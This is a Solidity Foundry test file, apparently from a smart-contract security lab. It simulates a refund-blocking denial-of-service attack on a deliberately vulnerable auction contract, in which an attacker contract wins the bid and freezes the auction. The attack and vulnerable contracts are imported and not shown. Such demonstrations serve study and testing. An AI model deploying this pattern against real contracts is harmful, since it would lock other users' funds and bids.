// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../vulnerable/DenialOfServiceVulnerable.sol";
import "../attacks/DenialOfServiceAttack.sol";

contract DenialOfServiceTest is Test {
    DenialOfServiceVulnerable public auction;
    DenialOfServiceAttack public attacker;

    address alice = address(0x1);
    address bob = address(0x2);
    address hacker = address(0x3);

    function setUp() public {
        auction = new DenialOfServiceVulnerable();
        attacker = new DenialOfServiceAttack(address(auction));

        vm.deal(alice, 10 ether);
        vm.deal(bob, 10 ether);
        vm.deal(hacker, 10 ether);
    }

    function testDenialOfServiceAttack() public {
        // 1. Alice bids 1 ETH normally
        vm.prank(alice);
        auction.bid{value: 1 ether}();
        assertEq(auction.highestBidder(), alice);

        // 2. Hacker bids 2 ETH via malicious contract (Alice gets refunded)
        vm.prank(hacker);
        attacker.attackBid{value: 2 ether}();
        assertEq(auction.highestBidder(), address(attacker));

        // 3. Bob tries to bid 3 ETH, but reverts because attacker blocks the refund
        vm.prank(bob);
        vm.expectRevert("Refund failed");
        auction.bid{value: 3 ether}();

        // Auction is permanently frozen on the attacker
        assertEq(auction.highestBidder(), address(attacker));
    }
}
